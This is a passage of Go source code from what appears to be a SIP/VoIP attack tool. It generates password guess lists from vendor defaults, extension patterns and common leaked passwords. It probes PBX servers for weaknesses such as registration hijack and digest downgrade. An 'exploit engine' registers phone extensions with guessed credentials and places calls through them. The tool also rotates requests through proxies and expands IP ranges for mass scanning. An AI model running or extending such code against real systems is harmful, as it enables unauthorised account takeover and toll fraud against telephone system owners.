	// Semantic variations: common naming conventions
	if len(ext) >= 3 {
		// Company convention: first 2 digits = floor, last 2 = room
		patterns = append(patterns, "floor"+ext[:len(ext)/2])
		patterns = append(patterns, "room"+ext[len(ext)/2:])
	}

	return patterns
}

func generatePasswords(ext string, serverType string) []string {
	var passwords []string

	// Level 1: Server-aware defaults
	if creds, ok := serverDefaultPasswords[serverType]; ok {
		for _, p := range creds {
			passwords = append(passwords, expandTemplate(p, ext))
		}
	}
	// Always include generic
	if serverType != "generic" {
		for _, p := range serverDefaultPasswords["generic"] {
			passwords = append(passwords, expandTemplate(p, ext))
		}
	}

	// Level 2: Pattern generator
	patterns := generatePasswordPatterns(ext)
	passwords = append(passwords, patterns...)

	// Level 3: Keyboard walk patterns
	keyboards := generateKeyboardPatterns()
	passwords = append(passwords, keyboards...)

	// Level 4: Date-based patterns
	datePatterns := generateDatePatterns(ext)
	passwords = append(passwords, datePatterns...)

	// Level 5: Common leaked password patterns (NLP-derived)
	leakedPatterns := generateLeakedPasswordPatterns(ext)
	passwords = append(passwords, leakedPatterns...)

	// Level 6: Phonetic/semantic mutations
	phoneticPatterns := generatePhoneticPasswords(ext)
	passwords = append(passwords, phoneticPatterns...)

	return dedup(passwords)
}

var serverDefaultPasswords = map[string][]string{
	"asterisk": {
		"{ext}", "password", "1234", "admin", "asterisk",
		"{ext}1234", "1234{ext}", "pass{ext}", "secret",
		"mypassword", "", "welcome", "changeme",
	},
	"freeswitch": {
		"1234", "{ext}", "ClueCon", "password", "freeswitch",
		"1234{ext}", "", "default", "CLUECON",
	},
	"3cx": {
		"{ext}", "{ext}@3cx", "admin", "3cx", "password",
		"1234", "", "3cxpass",
	},
	"cisco": {
		"cisco", "admin", "1234", "{ext}", "Cisco123",
		"admin123", "cisco123", "default",
	},
	"generic": {
		"{ext}", "1234", "password", "admin", "0000", "9999",
		"1111", "2222", "3333", "4444", "5555", "6666",
		"7777", "8888", "test", "test123", "12345", "123456",
		"654321", "111111", "000000", "pass", "qwerty",
		"abc123", "welcome", "login", "master", "root",
		"toor", "1qaz2wsx", "voip", "sip", "phone", "pbx", "",
	},
}

func expandTemplate(template, ext string) string {
	return strings.ReplaceAll(template, "{ext}", ext)
}

func generatePasswordPatterns(ext string) []string {
	n, _ := strconv.Atoi(ext)
	rev := reverseString(ext)
	var patterns []string

	patterns = append(patterns,
		ext+ext,
		"pass"+ext,
		ext+"!",
		ext+"@",
		ext+"#",
		ext+"$",
		ext+"123",
		ext+"1234",
		"12345"+ext,
		rev,
		fmt.Sprintf("%d", n+1),
		fmt.Sprintf("%d", n-1),
		ext+"2024",
		ext+"2025",
		ext+"2026",
		"2024"+ext,
		"2025"+ext,
		"2026"+ext,
		ext+"abc",
		ext+"pass",
		"p@ss"+ext,
		ext+"!@#",
	)

	if len(ext) >= 2 {
		patterns = append(patterns, ext+ext[:2])
		patterns = append(patterns, ext[len(ext)-2:]+ext)
	}

	// Leet speak
	replacer := strings.NewReplacer("a", "@", "e", "3", "i", "1", "o", "0", "s", "$")
	patterns = append(patterns, replacer.Replace(ext))

	return patterns
}

// generateKeyboardPatterns produces common keyboard-walk passwords
func generateKeyboardPatterns() []string {
	return []string{
		"qwerty", "qwerty123", "1qaz2wsx", "qazwsx",
		"zxcvbn", "asdfgh", "123qwe", "1q2w3e4r",
		"qwertyuiop", "asdfghjkl", "zxcvbnm",
		"1qazxsw2", "!@#$%", "q1w2e3r4",
		"zaq1xsw2", "!qaz2wsx", "1234qwer",
	}
}

// generateDatePatterns produces date-based passwords
func generateDatePatterns(ext string) []string {
	var patterns []string
	years := []string{"2020", "2021", "2022", "2023", "2024", "2025", "2026"}
	months := []string{"01", "06", "09", "12"}

	for _, y := range years {
		patterns = append(patterns, ext+y, y+ext, y)
		for _, m := range months {
			patterns = append(patterns, ext+y+m, y+m)
		}
	}
	return patterns
}

// generateLeakedPasswordPatterns uses patterns commonly found in leaked
// password databases — these are statistical patterns, not actual leaked data
func generateLeakedPasswordPatterns(ext string) []string {
	commonBases := []string{
		"password", "123456", "12345678", "qwerty", "abc123",
		"monkey", "master", "dragon", "111111", "baseball",
		"iloveyou", "trustno1", "sunshine", "princess", "football",
		"shadow", "superman", "michael", "ninja", "mustang",
	}

	var patterns []string
	for _, base := range commonBases {
		patterns = append(patterns, base)
		patterns = append(patterns, base+"1")
		patterns = append(patterns, base+"123")
		patterns = append(patterns, base+"!")
		patterns = append(patterns, titleCase(base)) // Fixed: was strings.Title (deprecated)
		patterns = append(patterns, strings.ToUpper(base))
	}

	// Combine with extension
	for _, base := range commonBases[:5] {
		patterns = append(patterns, ext+base, base+ext)
	}

	return patterns
}

// generatePhoneticPasswords creates passwords using phonetic/semantic mutations
func generatePhoneticPasswords(ext string) []string {
	var patterns []string

	// Phonetic substitutions (social engineering patterns)
	phonetics := map[string][]string{
		"a": {"@", "4"},
		"e": {"3"},
		"i": {"1", "!"},
		"o": {"0"},
		"s": {"$", "5"},
		"t": {"7"},
		"b": {"8"},
		"g": {"9"},
	}

	bases := []string{"password", "admin", ext, "voip" + ext}
	for _, base := range bases {
		// Apply each phonetic substitution
		for old, replacements := range phonetics {
			for _, repl := range replacements {
				mutated := strings.ReplaceAll(base, old, repl)
				if mutated != base {
					patterns = append(patterns, mutated)
				}
			}
		}
	}

	// Common passphrase-style patterns
	patterns = append(patterns,
		"letmein"+ext,
		"access"+ext,
		"welcome"+ext,
		ext+"welcome",
		"P@ssw0rd",
		"P@ss"+ext,
		ext+"P@ss",
	)

	return patterns
}

// loadWordlist loads a user-supplied wordlist file
func loadWordlist(filename string) []string {
	if filename == "" {
		return nil
	}
	f, err := os.Open(filename)
	if err != nil {
		return nil
	}
	defer f.Close()

	var words []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			words = append(words, line)
		}
	}
	return words
}

func reverseString(s string) string {
	runes := []rune(s)
	for i, j := 0, len(runes)-1; i < j; i, j = i+1, j-1 {
		runes[i], runes[j] = runes[j], runes[i]
	}
	return string(runes)
}

func dedup(items []string) []string {
	seen := make(map[string]bool)
	var result []string
	for _, item := range items {
		if !seen[item] {
			seen[item] = true
			result = append(result, item)
		}
	}
	return result
}

// ============================================================================
// 7. VULNERABILITY ENGINE — 10 Checks (all implemented)
// ============================================================================

type VulnResult struct {
	Server   string
	Port     int
	VulnType string
	Severity string
	Details  string
}

type VulnEngine struct {
	host     string
	port     int
	protocol string
	timeout  time.Duration
}

func NewVulnEngine(host string, port int, protocol string) *VulnEngine {
	cfg := getConfig()
	return &VulnEngine{
		host:     host,
		port:     port,
		protocol: protocol,
		timeout:  time.Duration(cfg.Timeout) * time.Second,
	}
}

// V1: No Authentication Required
func (v *VulnEngine) checkNoAuth(ext string) *VulnResult {
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    makeContact(ext),
		Headers:    map[string]string{"Expires": "3600"},
		Via:        makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode == 200 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V1_NO_AUTH",
			Severity: "CRITICAL",
			Details:  fmt.Sprintf("Extension %s accepts REGISTER without authentication", ext),
		}
	}
	return nil
}

// V2: Empty Password
func (v *VulnEngine) checkEmptyPassword(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil {
		return nil
	}
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(challenge, ext, "", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    makeContact(ext),
		Headers: map[string]string{
			"Authorization": authHeader,
			"Expires":       "3600",
		},
		Via: makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode == 200 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V2_EMPTY_PASS",
			Severity: "HIGH",
			Details:  fmt.Sprintf("Extension %s accepts empty password", ext),
		}
	}
	return nil
}

// V3: IP-Based Trust Bypass — tests if server trusts based on source IP
func (v *VulnEngine) checkIPTrust(ext string) *VulnResult {
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	// Send INVITE without any auth, pretending to be from a trusted IP
	// If the server processes the call without asking for auth, it trusts by IP
	uri := fmt.Sprintf("sip:%s@%s:%d", ext, v.host, v.port)
	callID := generateCallID()
	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf("<sip:trusted@%s>;tag=%s", v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    makeContact("trusted"),
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
		Via:  makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)

	// CANCEL immediately
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
		Via:        req.Via,
	}
	_ = transport.Send(buildSIPRequest(cancelReq))

	// If server processes without 401/407, it trusts the IP
	if resp.StatusCode == 100 || resp.StatusCode == 180 || resp.StatusCode == 183 || resp.StatusCode == 200 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V3_IP_TRUST",
			Severity: "HIGH",
			Details:  fmt.Sprintf("Server processes calls without auth for ext %s — possible IP-based trust", ext),
		}
	}
	return nil
}

// V4: Static Nonce Detection
func (v *VulnEngine) checkStaticNonce() *VulnResult {
	var nonces []string

	for i := 0; i < 3; i++ {
		transport, err := createTransport(v.host, v.port, v.protocol)
		if err != nil {
			return nil
		}

		uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
		req := &SIPRequest{
			Method:     "REGISTER",
			RequestURI: uri,
			From:       fmt.Sprintf("<sip:test@%s>;tag=%s", v.host, generateTag()),
			To:         fmt.Sprintf("<sip:test@%s>", v.host),
			Via:        makeVia(transport.Protocol()),
		}

		raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
		transport.Close()

		if err != nil {
			continue
		}
		resp := parseSIPResponse(raw)
		if resp.WWWAuth != nil && resp.WWWAuth.Nonce != "" {
			nonces = append(nonces, resp.WWWAuth.Nonce)
		}
		time.Sleep(500 * time.Millisecond)
	}

	if len(nonces) >= 3 && nonces[0] == nonces[1] && nonces[1] == nonces[2] {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V4_STATIC_NONCE",
			Severity: "MEDIUM",
			Details:  "Server uses static nonce — enables replay/offline attacks",
		}
	}
	return nil
}

// V5: Algorithm Downgrade
func (v *VulnEngine) checkAlgoDowngrade(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil || strings.ToUpper(challenge.Algorithm) != "SHA-256" {
		return nil
	}
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	forcedChallenge := *challenge
	forcedChallenge.Algorithm = "MD5"

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(&forcedChallenge, ext, "test", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Headers: map[string]string{
			"Authorization": authHeader,
		},
		Via: makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode != 403 && resp.StatusCode != 400 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V5_ALGO_DOWNGRADE",
			Severity: "MEDIUM",
			Details:  "Server accepts MD5 when SHA-256 is offered",
		}
	}
	return nil
}

// V6: QOP Bypass
func (v *VulnEngine) checkQOPBypass(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil || challenge.QOP == "" {
		return nil
	}
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	noQopChallenge := *challenge
	noQopChallenge.QOP = ""

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(&noQopChallenge, ext, "test", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Headers: map[string]string{
			"Authorization": authHeader,
		},
		Via: makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode != 403 && resp.StatusCode != 400 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V6_QOP_BYPASS",
			Severity: "MEDIUM",
			Details:  "Server accepts auth without QOP when QOP is required",
		}
	}
	return nil
}

// V7: Anonymous INVITE
func (v *VulnEngine) checkAnonInvite(ext string) *VulnResult {
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s@%s:%d", ext, v.host, v.port)
	callID := generateCallID()
	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf(`"Anonymous" <sip:anonymous@anonymous.invalid>;tag=%s`, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    makeContact("anonymous"),
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
		Via:  makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)

	// CANCEL immediately
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
		Via:        req.Via,
	}
	_ = transport.Send(buildSIPRequest(cancelReq))

	if resp.StatusCode == 100 || resp.StatusCode == 180 || resp.StatusCode == 183 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V7_ANON_INVITE",
			Severity: "HIGH",
			Details:  fmt.Sprintf("Server allows anonymous calls to extension %s", ext),
		}
	}
	return nil
}

// V8: Registration Hijack — tests if server allows re-registration over existing binding
func (v *VulnEngine) checkRegistrationHijack(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil {
		return nil
	}

	// Try to register the same extension from a different Contact
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	// Use a spoofed Contact address (different from current binding)
	spoofedContact := fmt.Sprintf("<sip:%s@%s:9999>", ext, localIP)

	authHeader := buildAuthHeader(challenge, ext, ext, "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    spoofedContact,
		Headers: map[string]string{
			"Authorization": authHeader,
			"Expires":       "3600",
		},
		Via: makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	// If 200 OK with the same simple creds, the server allows easy rebinding
	if resp.StatusCode == 200 {
		// Check if Contact header in response contains our spoofed address
		contactResp := resp.Headers["Contact"]
		if contactResp == "" {
			contactResp = resp.Headers["contact"]
		}
		if strings.Contains(contactResp, ":9999") {
			return &VulnResult{
				Server:   v.host,
				Port:     v.port,
				VulnType: "V8_REG_HIJACK",
				Severity: "CRITICAL",
				Details:  fmt.Sprintf("Extension %s can be re-registered from different contact — registration hijack possible", ext),
			}
		}
	}
	return nil
}

// V9: TLS Support Check
func (v *VulnEngine) checkTLSSupport() *VulnResult {
	tlsPort := 5061
	conn, err := tls.DialWithDialer(
		&net.Dialer{Timeout: 5 * time.Second},
		"tcp",
		fmt.Sprintf("%s:%d", v.host, tlsPort),
		&tls.Config{InsecureSkipVerify: true},
	)
	if err != nil {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V9_NO_TLS",
			Severity: "MEDIUM",
			Details:  "Server does not support TLS on port 5061",
		}
	}
	defer conn.Close()

	// Check TLS version
	state := conn.ConnectionState()
	if state.Version < tls.VersionTLS12 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "V9_WEAK_TLS",
			Severity: "MEDIUM",
			Details:  fmt.Sprintf("Server supports weak TLS version: %#04x", state.Version),
		}
	}

	return nil
}

// V10: CVE Version Match
type CVECheck struct {
	Product  string
	Version  string
	CVE      string
	Severity string
}

var cveDatabase = []CVECheck{
	{"Asterisk", "18.10.0", "CVE-2022-26498", "CRITICAL"},
	{"Asterisk", "16.8.0", "CVE-2019-18610", "CRITICAL"},
	{"Asterisk", "18.15.0", "CVE-2022-42889", "HIGH"},
	{"Asterisk", "21.0.0", "CVE-2023-49294", "HIGH"},
	{"Asterisk", "20.5.1", "CVE-2023-49786", "HIGH"},
	{"FreeSWITCH", "1.10.7", "CVE-2021-37624", "HIGH"},
	{"FreeSWITCH", "1.10.9", "CVE-2023-40018", "HIGH"},
	{"Kamailio", "5.5.0", "CVE-2021-33554", "HIGH"},
	{"Kamailio", "5.7.0", "CVE-2023-33965", "HIGH"},
	{"OpenSIPS", "3.1.7", "CVE-2021-37857", "MEDIUM"},
	{"OpenSIPS", "3.3.0", "CVE-2023-27596", "HIGH"},
}

func (v *VulnEngine) checkCVE(banner string) []VulnResult {
	var results []VulnResult

	versionRe := regexp.MustCompile(`(\d+\.\d+\.?\d*)`)
	vMatch := versionRe.FindString(banner)
	if vMatch == "" {
		return nil
	}

	for _, cve := range cveDatabase {
		if strings.Contains(strings.ToLower(banner), strings.ToLower(cve.Product)) {
			if compareVersions(vMatch, cve.Version) < 0 {
				results = append(results, VulnResult{
					Server:   v.host,
					Port:     v.port,
					VulnType: cve.CVE,
					Severity: cve.Severity,
					Details:  fmt.Sprintf("%s %s is vulnerable to %s (fixed in %s)", cve.Product, vMatch, cve.CVE, cve.Version),
				})
			}
		}
	}
	return results
}

func compareVersions(a, b string) int {
	aParts := strings.Split(a, ".")
	bParts := strings.Split(b, ".")

	maxLen := len(aParts)
	if len(bParts) > maxLen {
		maxLen = len(bParts)
	}

	for i := 0; i < maxLen; i++ {
		var av, bv int
		if i < len(aParts) {
			av, _ = strconv.Atoi(aParts[i])
		}
		if i < len(bParts) {
			bv, _ = strconv.Atoi(bParts[i])
		}
		if av < bv {
			return -1
		}
		if av > bv {
			return 1
		}
	}
	return 0
}

// runVulnScan runs all 10 vulnerability checks
func (v *VulnEngine) runVulnScan(ext string, challenge *DigestChallenge, banner string) []VulnResult {
	var results []VulnResult

	// V1: No Auth
	if r := v.checkNoAuth(ext); r != nil {
		results = append(results, *r)
	}
	// V2: Empty Password
	if r := v.checkEmptyPassword(ext, challenge); r != nil {
		results = append(results, *r)
	}
	// V3: IP-Based Trust
	if r := v.checkIPTrust(ext); r != nil {
		results = append(results, *r)
	}
	// V4: Static Nonce
	if r := v.checkStaticNonce(); r != nil {
		results = append(results, *r)
	}
	// V5: Algorithm Downgrade
	if r := v.checkAlgoDowngrade(ext, challenge); r != nil {
		results = append(results, *r)
	}
	// V6: QOP Bypass
	if r := v.checkQOPBypass(ext, challenge); r != nil {
		results = append(results, *r)
	}
	// V7: Anonymous INVITE
	if r := v.checkAnonInvite(ext); r != nil {
		results = append(results, *r)
	}
	// V8: Registration Hijack
	if r := v.checkRegistrationHijack(ext, challenge); r != nil {
		results = append(results, *r)
	}
	// V9: TLS Support
	if r := v.checkTLSSupport(); r != nil {
		results = append(results, *r)
	}
	// V10: CVE Match
	cveResults := v.checkCVE(banner)
	results = append(results, cveResults...)

	return results
}

// ============================================================================
// 8. EXPLOIT ENGINE — Registration + Credential Testing
// ============================================================================

type RegisteredSession struct {
	Server       string    `json:"server"`
	Port         int       `json:"port"`
	Extension    string    `json:"extension"`
	Username     string    `json:"username"`
	Password     string    `json:"password"`
	ExploitType  string    `json:"exploit_type"`
	Transport    string    `json:"transport"`
	Realm        string    `json:"realm"`
	RegisteredAt time.Time `json:"registered_at"`
}

func tryRegister(host string, port int, protocol, ext, username, password string) (*RegisteredSession, *DigestChallenge) {
	transport, err := createTransport(host, port, protocol)
	if err != nil {
		return nil, nil
	}
	defer transport.Close()

	cfg := getConfig()
	timeout := time.Duration(cfg.Timeout) * time.Second
	uri := fmt.Sprintf("sip:%s:%d", host, port)

	// Step 1: Initial REGISTER (expect 401)
	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, host),
		Contact:    makeContact(ext),
		Headers:    map[string]string{"Expires": "3600"},
		Via:        makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), timeout)
	if err != nil {
		return nil, nil
	}

	resp := parseSIPResponse(raw)

	// If 200 OK without auth → NO_AUTH exploit
	if resp.StatusCode == 200 {
		return &RegisteredSession{
			Server:       host,
			Port:         port,
			Extension:    ext,
			Username:     username,
			Password:     "",
			ExploitType:  "no_auth",
			Transport:    transport.Protocol(),
			RegisteredAt: time.Now(),
		}, nil
	}

	if resp.StatusCode != 401 && resp.StatusCode != 407 {
		return nil, nil
	}

	if resp.WWWAuth == nil {
		return nil, nil
	}

	challenge := resp.WWWAuth

	// Step 2: REGISTER with credentials
	transport2, err := createTransport(host, port, protocol)
	if err != nil {
		return nil, challenge
	}
	defer transport2.Close()

	authHeader := buildAuthHeader(challenge, username, password, "REGISTER", uri)
	authKey := "Authorization"
	if resp.StatusCode == 407 {
		authKey = "Proxy-Authorization"
	}

	req2 := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, host),
		Contact:    makeContact(ext),
		CSeq:       2,
		Headers: map[string]string{
			authKey:   authHeader,
			"Expires": "3600",
		},
		Via: makeVia(transport2.Protocol()),
	}

	raw2, err := sendAndReceive(transport2, buildSIPRequest(req2), timeout)
	if err != nil {
		return nil, challenge
	}

	resp2 := parseSIPResponse(raw2)
	if resp2.StatusCode == 200 {
		exploitType := "default_cred"
		if password == "" {
			exploitType = "empty_pass"
		}
		return &RegisteredSession{
			Server:       host,
			Port:         port,
			Extension:    ext,
			Username:     username,
			Password:     password,
			ExploitType:  exploitType,
			Transport:    transport2.Protocol(),
			Realm:        challenge.Realm,
			RegisteredAt: time.Now(),
		}, challenge
	}

	return nil, challenge
}

// ============================================================================
// 9. CALL TEST ENGINE — with 407 Proxy-Authenticate handling
// ============================================================================

type CallTestResult struct {
	Session     RegisteredSession
	Destination string
	StatusCode  int
	Reason      string
	Success     bool
}

func placeTestCall(session *RegisteredSession, destination string) *CallTestResult {
	transport, err := createTransport(session.Server, session.Port, session.Transport)
	if err != nil {
		return nil
	}
	defer transport.Close()

	cfg := getConfig()
	timeout := time.Duration(cfg.Timeout) * time.Second
	uri := fmt.Sprintf("sip:%s@%s:%d", destination, session.Server, session.Port)
	callID := generateCallID()
	fromTag := generateTag()

	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", session.Extension, session.Server, fromTag),
		To:         fmt.Sprintf("<sip:%s@%s>", destination, session.Server),
		Contact:    makeContact(session.Extension),
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
		Via:  makeVia(transport.Protocol()),
	}

	// Pre-emptive auth if we have credentials
	if session.Password != "" && session.Realm != "" {
		challenge := &DigestChallenge{
			Realm:     session.Realm,
			Nonce:     randomHex(16),
			Algorithm: "MD5",
			QOP:       "auth",
		}
		authHeader := buildAuthHeader(challenge, session.Username, session.Password, "INVITE", uri)
		req.Headers["Authorization"] = authHeader
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(req), timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)

	// Handle 407 Proxy-Authenticate by re-sending with Proxy-Authorization
	if resp.StatusCode == 407 && resp.WWWAuth != nil && session.Password != "" {
		transport2, err2 := createTransport(session.Server, session.Port, session.Transport)
		if err2 == nil {
			defer transport2.Close()

			proxyAuth := buildAuthHeader(resp.WWWAuth, session.Username, session.Password, "INVITE", uri)
			req.CSeq = 2
			req.Headers["Proxy-Authorization"] = proxyAuth
			req.Via = makeVia(transport2.Protocol())

			raw2, err2 := sendAndReceive(transport2, buildSIPRequest(req), timeout)
			if err2 == nil {
				resp = parseSIPResponse(raw2)
			}
		}
	}

	// Always CANCEL to clean up
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
		Via:        req.Via,
	}
	_ = transport.Send(buildSIPRequest(cancelReq))

	result := &CallTestResult{
		Session:     *session,
		Destination: destination,
		StatusCode:  resp.StatusCode,
		Reason:      resp.Reason,
	}

	switch resp.StatusCode {
	case 100, 180, 183, 486:
		result.Success = true
	default:
		result.Success = false
	}

	return result
}

func buildMinimalSDP() string {
	return "v=0\r\n" +
		"o=sipcheck 0 0 IN IP4 " + localIP + "\r\n" +
		"s=SipCeo\r\n" +
		"c=IN IP4 " + localIP + "\r\n" +
		"t=0 0\r\n" +
		"m=audio 8000 RTP/AVP 0 8 101\r\n" +
		"a=rtpmap:0 PCMU/8000\r\n" +
		"a=rtpmap:8 PCMA/8000\r\n" +
		"a=rtpmap:101 telephone-event/8000\r\n"
}

// ============================================================================
// 10. ADAPTIVE RATE CONTROLLER
// ============================================================================

type RateController struct {
	delay          time.Duration
	consecutive429 int
	mu             sync.Mutex
}

func NewRateController() *RateController {
	return &RateController{
		delay: 10 * time.Millisecond,
	}
}

func (r *RateController) adjust(statusCode int) {
	r.mu.Lock()
	defer r.mu.Unlock()

	switch statusCode {
	case 429, 503:
		r.consecutive429++
		r.delay *= 2
		if r.delay > 2*time.Second {
			r.delay = 2 * time.Second
		}
	case 200, 401, 403, 404:
		r.consecutive429 = 0
		if r.delay > 10*time.Millisecond {
			r.delay -= 5 * time.Millisecond
		}
	}
}

// ============================================================================
// 11. PROXY POOL — optional SOCKS/HTTP proxy rotation
// ============================================================================

type ProxyPool struct {
	proxies []string
	index   int
	mu      sync.Mutex
}

func NewProxyPool(filename string) *ProxyPool {
	pool := &ProxyPool{}
	if filename == "" {
		return pool
	}

	f, err := os.Open(filename)
	if err != nil {
		return pool
	}
	defer f.Close()

	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			pool.proxies = append(pool.proxies, line)
		}
	}
	return pool
}

func (p *ProxyPool) Next() string {
	p.mu.Lock()
	defer p.mu.Unlock()

	if len(p.proxies) == 0 {
		return ""
	}
	proxy := p.proxies[p.index%len(p.proxies)]
	p.index++
	return proxy
}

func (p *ProxyPool) Size() int {
	return len(p.proxies)
}

// ============================================================================
// 12. TARGET PARSING (IP, CIDR, Range, Domain)
// ============================================================================

type Target struct {
	Host     string
	Port     int
	Protocol string
}

func parseTargets(filename string) ([]Target, error) {
	f, err := os.Open(filename)
	if err != nil {
		return nil, fmt.Errorf("open targets file: %w", err)
	}
	defer f.Close()

	var targets []Target
	scanner := bufio.NewScanner(f)

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}

		parsed := parseSingleTarget(line)
		targets = append(targets, parsed...)
	}

	return targets, scanner.Err()
}

func parseSingleTarget(line string) []Target {
	if idx := strings.Index(line, "#"); idx >= 0 {
		line = strings.TrimSpace(line[:idx])
	}

	cfg := getConfig()

	// Check for CIDR: 192.168.1.0/24:5060
	if strings.Contains(line, "/") {
		return parseCIDR(line)
	}

	// Check for range: 192.168.1.1-50:5060
	if matched, _ := regexp.MatchString(`\d+-\d+`, line); matched {
		return parseRange(line)
	}

	// Regular target: host:port or host:port:protocol or domain
	parts := strings.Split(line, ":")
	host := parts[0]
	port := 5060
	protocol := cfg.Transport

	if len(parts) >= 2 {
